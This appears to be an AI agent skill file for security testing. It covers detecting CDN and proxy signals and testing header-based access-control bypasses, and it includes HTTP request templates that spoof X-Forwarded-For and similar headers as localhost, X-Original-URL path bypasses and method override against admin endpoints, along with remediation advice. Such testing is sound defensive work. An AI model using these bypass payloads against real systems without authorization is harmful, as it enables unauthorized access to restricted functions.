---
name: SKILL-header-attacks
description: Detect IP-based controls via CDN headers and generate bypass payloads for X-Forwarded-For, X-Original-URL, etc.
---

# Header Attack Analysis

## What We're Testing

Many applications use reverse proxies or CDNs that trust certain headers to communicate the client's real IP. If the application then makes access control decisions based on IP, an attacker can spoof that IP to bypass restrictions.

Key attack classes:
- **IP allowlist bypass** — spoof `X-Forwarded-For: 127.0.0.1` to appear as localhost
- **Path bypass** — use `X-Original-URL: /admin` to bypass path-based ACLs on the reverse proxy
- **Method override** — use `X-HTTP-Method-Override: DELETE` to bypass method restrictions

## When to Use

Load during **Phase 3** for any 401/403 endpoints, or after CDN signals are detected in response headers.

---

## Workflow

### Step 1 — Analyze

```python
from lib.header_attack_detector import HeaderAttackDetector

had = HeaderAttackDetector()
results = had.analyze(burp_entries)
findings = had.get_findings(burp_entries)
report = had.generate_report(results)
```

### Step 2 — CDN Detection

The analyzer detects these CDN/proxy signals from response headers:

| Response Header | CDN / Infrastructure |
|-----------------|---------------------|
| `CF-Ray` | Cloudflare |
| `X-Amz-Cf-Id` | Amazon CloudFront |
| `X-Served-By` | Fastly |
| `X-Cache` | Generic CDN cache |
| `Via` | Reverse proxy |
| `X-Varnish` | Varnish |
| `X-Azure-Ref` | Azure CDN |

### Step 3 — Test IP Bypass Headers

For endpoints returning **401/403 with CDN headers**, test in Burp Repeater:

```http
GET /admin/users HTTP/1.1
Host: api.example.com
Authorization: Bearer <low_priv_token>
X-Forwarded-For: 127.0.0.1

---

GET /admin/users HTTP/1.1
X-Real-IP: 127.0.0.1

---

GET /admin/users HTTP/1.1
X-Originating-IP: 127.0.0.1

---

GET /admin/users HTTP/1.1
True-Client-IP: 127.0.0.1
```

**Interpretation:**
- Same 403 with all headers → IP headers not trusted
- 200 with one of the headers → **Confirmed bypass**

### Step 4 — Test Path Bypass Headers

For endpoints returning **403** (path-based restriction), test:

```http
GET / HTTP/1.1
Host: api.example.com
X-Original-URL: /admin/config

---

GET / HTTP/1.1
X-Rewrite-URL: /admin/users

---

GET /admin/config HTTP/1.1
X-HTTP-Method-Override: GET
```

### Step 5 — Save Report

```python
from pathlib import Path
Path("output/findings/header_attacks.md").write_text(report, encoding="utf-8")
```

---

## Evidence Requirements

A confirmed finding MUST show:
1. Original request → 403 (normal behaviour)
2. Header-injected request → 200 or change in response (bypass confirmed)
3. The specific header and value that caused the bypass

---

## Severity Mapping

| Scenario | Severity |
|----------|----------|
| IP bypass → admin panel access | Critical |
| IP bypass → unauthenticated endpoint | High |
| Path bypass → internal API | High |
| CDN header forwarding → IP spoofing possible | Medium |
| Method override → DELETE/PUT enabled | Medium |

---

## Remediation

> "Strip `X-Forwarded-For`, `X-Real-IP`, and similar headers at the outermost perimeter unless they originate from trusted upstream proxies.
> Do not make authorization decisions based on headers that the end client can set.
> Disable `X-Original-URL` / `X-Rewrite-URL` processing in Nginx/Apache unless explicitly required.
> Use network-level IP allowlisting rather than header-based IP checks."
